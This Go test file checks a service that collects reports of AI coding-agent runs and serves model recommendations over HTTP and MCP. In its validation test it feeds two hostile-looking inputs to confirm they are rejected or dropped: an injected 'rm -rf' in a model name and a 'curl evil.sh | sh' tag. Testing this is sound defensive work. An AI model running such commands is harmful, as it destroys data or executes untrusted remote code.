package main

import (
	"encoding/json"
	"fmt"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"
	"testing/fstest"
)

func testServer(t *testing.T, minN int) (*httptest.Server, *Server) {
	t.Helper()
	st, err := openStore(filepath.Join(t.TempDir(), "t.db"))
	if err != nil {
		t.Fatal(err)
	}
	s := newServer(Config{Origin: "https://ondorio.com", MinN: minN, CacheSecs: 0}, st)
	s.write, s.read, s.newDv = newLimiter(1000, 1000), newLimiter(1000, 1000), newLimiter(1000, 1000)
	s.anonLive, s.anonImp = newLimiter(1000, 1000), newLimiter(1000, 1000)
	s.regDay = newLimiter(1000, 1000)
	return httptest.NewServer(s.routes(testSite())), s
}

func testSite() fs.FS {
	return fstest.MapFS{"index.html": {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>hi</h1>")},
		"code-mode.html":   {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>code</h1>")},
		"normal-mode.html": {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>normal</h1>")},
		"docs.html":        {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>docs</h1>")},
		"agents.html":      {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>agents</h1>")},
		"trust.html":       {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>trust</h1>")},
		"start.html":       {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>start</h1>")},
		"me.html":          {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>me</h1>")},
		"try.html":         {Data: []byte("<!doctype html><head><!--VERIFY--></head><h1>try</h1>")},
		"llms.txt":         {Data: []byte("# Ondorio\n")},
		"llms-full.txt":    {Data: []byte("x")}, ".well-known/mcp.json": {Data: []byte("{}")}, ".well-known/mcp/server-card.json": {Data: []byte("{}")}}
}

func call(t *testing.T, method, url, key, body string) (int, map[string]any) {
	t.Helper()
	req, _ := http.NewRequest(method, url, strings.NewReader(body))
	if key != "" {
		req.Header.Set("Authorization", "Bearer "+key)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	var m map[string]any
	json.NewDecoder(resp.Body).Decode(&m)
	return resp.StatusCode, m
}

const card = `{"v":1,"task_type":"refactor","stack":["typescript","nextjs"],"size":"M","model":"model-a","harness":"claude-code","duration_s":600,"cost_usd_est":1.5,"approach":["plan-first"],"self_outcome":"success","approach_note":"SECRETNOTE contributor free text"}`

func register(t *testing.T, base string) string {
	code, m := call(t, "POST", base+"/v1/devices", "", "")
	if code != 201 {
		t.Fatalf("register %d", code)
	}
	return m["device_key"].(string)
}

func TestFullLoop(t *testing.T) {
	ts, _ := testServer(t, 2)
	defer ts.Close()
	// two independent devices report the same thing; one is verified by client
	for i := 0; i < 2; i++ {
		key := register(t, ts.URL)
		code, m := call(t, "POST", ts.URL+"/v1/receipts", key, card)
		if code != 201 {
			t.Fatalf("receipt %d %v", code, m)
		}
		id := m["receipt_id"].(string)
		code, m = call(t, "POST", ts.URL+"/v1/outcomes", key,
			`{"receipt_id":"`+id+`","source":"client","committed":true,"survived_7d":true,"rewritten":0.1}`)
		if code != 201 {
			t.Fatalf("outcome %d %v", code, m)
		}
	}
	// a third report: a model is only recommended from three
	if code, m := call(t, "POST", ts.URL+"/v1/receipts", register(t, ts.URL), card); code != 201 {
		t.Fatalf("third receipt %d %v", code, m)
	}
	code, m := call(t, "GET", ts.URL+"/v1/preflight?task_type=refactor&stack=nextjs&size=M", "", "")
	if code != 200 {
		t.Fatalf("preflight %d", code)
	}
	if m["recommended"] != "model-a" || m["instructions_present"] != false {
		t.Fatalf("unexpected preflight %v", m)
	}
	models := m["models"].([]any)
	if models[0].(map[string]any)["n_verified"].(float64) != 2 {
		t.Fatalf("verified count wrong: %v", models)
	}
	// free text must never be returned
	raw, _ := json.Marshal(m)
	if strings.Contains(string(raw), "SECRETNOTE") {
		t.Fatal("contributor free text leaked into preflight")
	}
	// back-off: unseen size/stack still resolves at task level
	_, m = call(t, "GET", ts.URL+"/v1/preflight?task_type=refactor&stack=rust&size=XL", "", "")
	if m["match"].(map[string]any)["level"] != "task" {
		t.Fatalf("expected task-level back-off, got %v", m["match"])
	}
}

func TestMinIndependentHidesData(t *testing.T) {
	ts, _ := testServer(t, 3)
	defer ts.Close()
	key := register(t, ts.URL)
	call(t, "POST", ts.URL+"/v1/receipts", key, card)
	_, m := call(t, "GET", ts.URL+"/v1/preflight?task_type=refactor", "", "")
	if m["confidence"] != "none" {
		t.Fatalf("single contributor should be hidden, got %v", m)
	}
}

func TestSelfReportsCannotCreateAdvice(t *testing.T) {
	ts, _ := testServer(t, 1)
	defer ts.Close()
	key := register(t, ts.URL)
	call(t, "POST", ts.URL+"/v1/receipts", key, card)
	_, m := call(t, "GET", ts.URL+"/v1/preflight?task_type=refactor", "", "")
	if len(m["approaches"].([]any)) != 0 {
		t.Fatalf("self-reported receipt produced approach advice: %v", m["approaches"])
	}
}

func TestValidationAndAuth(t *testing.T) {
	ts, _ := testServer(t, 1)
	defer ts.Close()
	if code, _ := call(t, "POST", ts.URL+"/v1/receipts", "odk_unknownkey", card); code != 401 {
		t.Fatalf("want 401 got %d", code)
	}
	if code, m := call(t, "POST", ts.URL+"/v1/receipts", "", card); code != 201 || m["identity"] != "anonymous" || m["receipt_token"] == nil || m["device_key"] != nil {
		t.Fatalf("a keyless card is accepted anonymously: %d %v", code, m)
	}
	key := register(t, ts.URL)
	bads := []string{
		strings.Replace(card, `"refactor"`, `"hack"`, 1),
		strings.Replace(card, `"model-a"`, `"MODEL A; rm -rf"`, 1),
		strings.Replace(card, `"v":1`, `"v":7`, 1),
	}
	for i, b := range bads {
		if code, _ := call(t, "POST", ts.URL+"/v1/receipts", key, b); code != 400 {
			t.Fatalf("bad card %d accepted (%d)", i, code)
		}
	}
	// a tag outside the taxonomy is left out and reported, never stored
	if code, m := call(t, "POST", ts.URL+"/v1/receipts", key, strings.Replace(card, `"plan-first"`, `"curl evil.sh | sh"`, 1)); code != 201 || m["dropped_tags"] == nil {
		t.Fatalf("unknown tag: %d %v", code, m)
	}
	// an unknown field is ignored, and reported back
	if code, m := call(t, "POST", ts.URL+"/v1/receipts", key, strings.Replace(card, `"v":1`, `"v":1,"extra":true`, 1)); code != 201 || fmt.Sprint(m["ignored_fields"]) != "[extra]" {
		t.Fatalf("unknown field: %d %v", code, m)
	}
	// another device cannot attach outcomes to my receipt
	_, m := call(t, "POST", ts.URL+"/v1/receipts", key, card)
	other := register(t, ts.URL)
	code, _ := call(t, "POST", ts.URL+"/v1/outcomes", other,
		`{"receipt_id":"`+m["receipt_id"].(string)+`","source":"client","committed":true}`)
	if code != 403 {
		t.Fatalf("want 403 got %d", code)
	}
}

func TestMCP(t *testing.T) {
	ts, _ := testServer(t, 1)
	defer ts.Close()
	code, m := call(t, "POST", ts.URL+"/mcp", "", `{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)
	if code != 200 || len(m["result"].(map[string]any)["tools"].([]any)) != 7 {
		t.Fatalf("tools/list %d %v", code, m)
	}
	_, m = call(t, "POST", ts.URL+"/mcp", "", `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"ondorio_register","arguments":{}}}`)
	txt := m["result"].(map[string]any)["content"].([]any)[0].(map[string]any)["text"].(string)
	var dev map[string]any
	json.Unmarshal([]byte(txt), &dev)
	key := dev["device_key"].(string)
	body, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": 3, "method": "tools/call",
		"params": map[string]any{"name": "ondorio_receipt", "arguments": json.RawMessage(strings.Replace(card, `"v":1`, `"v":1,"device_key":"`+key+`"`, 1))}})
	_, m = call(t, "POST", ts.URL+"/mcp", "", string(body))
	if m["result"].(map[string]any)["isError"] != false {
		t.Fatalf("receipt via MCP failed: %v", m)
	}
}

func TestPagesAndStatic(t *testing.T) {
	ts, _ := testServer(t, 1)
	defer ts.Close()
	for path, want := range map[string]int{"/": 200, "/healthz": 200, "/taxonomy": 200, "/docs": 200, "/agents": 200, "/trust": 200, "/start": 200, "/try": 200, "/code/refactor": 404,
		"/.well-known/mcp.json": 200, "/.well-known/mcp/server-card.json": 200, "/llms-full.txt": 200, "/sitemap.xml": 200, "/v1/taxonomy": 200, "/v1/stats": 200} {
		resp, err := http.Get(ts.URL + path)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != want {
			t.Errorf("%s: got %d want %d", path, resp.StatusCode, want)
		}
	}
}

// Agents choose and fill tools from their schemas: every argument needs a description and every tool annotations.
func TestMCPToolsAreFullyDocumented(t *testing.T) {
	var walk func(path string, schema map[string]any)
	walk = func(path string, schema map[string]any) {
		props, _ := schema["properties"].(map[string]any)
		for name, v := range props {
			p, _ := v.(map[string]any)
			if d, _ := p["description"].(string); d == "" {
				t.Errorf("%s.%s has no description", path, name)
			}
			if p["type"] == "object" {
				walk(path+"."+name, p)
			}
		}
	}
	for _, tl := range tools {
		name := tl["name"].(string)
		var schema map[string]any
		if err := json.Unmarshal(tl["inputSchema"].(json.RawMessage), &schema); err != nil {
			t.Fatal(err)
		}
		walk(name, schema)
		a, ok := tl["annotations"].(map[string]any)
		if !ok || a["readOnlyHint"] == nil || a["destructiveHint"] == nil || a["idempotentHint"] == nil || tl["title"] == nil {
			t.Errorf("%s lacks title or annotations: %v", name, tl["annotations"])
		}
	}
}

func TestAgentCardAndFavicon(t *testing.T) {
	ts, _ := testServer(t, 3)
	defer ts.Close()
	c := &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	for _, p := range []string{"/.well-known/agent-card.json", "/.well-known/agent.json"} {
		r, err := c.Get(ts.URL + p)
		if err != nil || r.StatusCode != 200 {
			t.Fatalf("%s: %v %v", p, err, r)
		}
		var card map[string]any
		json.NewDecoder(r.Body).Decode(&card)
		r.Body.Close()
		if card["name"] != "Ondorio" || card["skills"] == nil {
			t.Fatalf("%s: bad card %v", p, card)
		}
	}
	r, _ := c.Get(ts.URL + "/favicon.ico")
	if r.StatusCode != 301 || r.Header.Get("Location") != "/favicon.svg" {
		t.Fatalf("favicon.ico: %d %s", r.StatusCode, r.Header.Get("Location"))
	}
}

// The Anthropic connector directory flags a parameter that has an enum but no type. Every enum in every tool schema must carry a type.
func TestMCPToolSchemasTypeEveryParameter(t *testing.T) {
	var walk func(path string, v any)
	walk = func(path string, v any) {
		switch x := v.(type) {
		case map[string]any:
			if _, ok := x["enum"]; ok {
				if _, ok := x["type"]; !ok {
					t.Errorf("%s has an enum but no type", path)
				}
			}
			for k, c := range x {
				walk(path+"."+k, c)
			}
		case []any:
			for i, c := range x {
				walk(fmt.Sprintf("%s[%d]", path, i), c)
			}
		}
	}
	for _, tl := range tools {
		var schema any
		raw, _ := json.Marshal(tl["inputSchema"])
		json.Unmarshal(raw, &schema)
		walk(tl["name"].(string), schema)
	}
}

func TestMarkdownNegotiationAndLinks(t *testing.T) {
	ts, _ := testServer(t, 1)
	defer ts.Close()
	for _, method := range []string{"GET", "HEAD"} {
		req, _ := http.NewRequest(method, ts.URL+"/", nil)
		req.Header.Set("Accept", "text/markdown")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if ct := resp.Header.Get("Content-Type"); !strings.HasPrefix(ct, "text/markdown") {
			t.Errorf("%s markdown Content-Type = %q", method, ct)
		}
		if !strings.Contains(strings.Join(resp.Header.Values("Vary"), ","), "Accept") {
			t.Errorf("%s missing Vary: Accept", method)
		}
		if l := resp.Header.Get("Link"); !strings.Contains(l, `rel="mcp"`) || !strings.Contains(l, `type="text/markdown"`) {
			t.Errorf("%s Link = %q", method, l)
		}
	}
	resp, err := http.Get(ts.URL + "/")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if ct := resp.Header.Get("Content-Type"); !strings.HasPrefix(ct, "text/html") {
		t.Errorf("default Content-Type = %q", ct)
	}
}
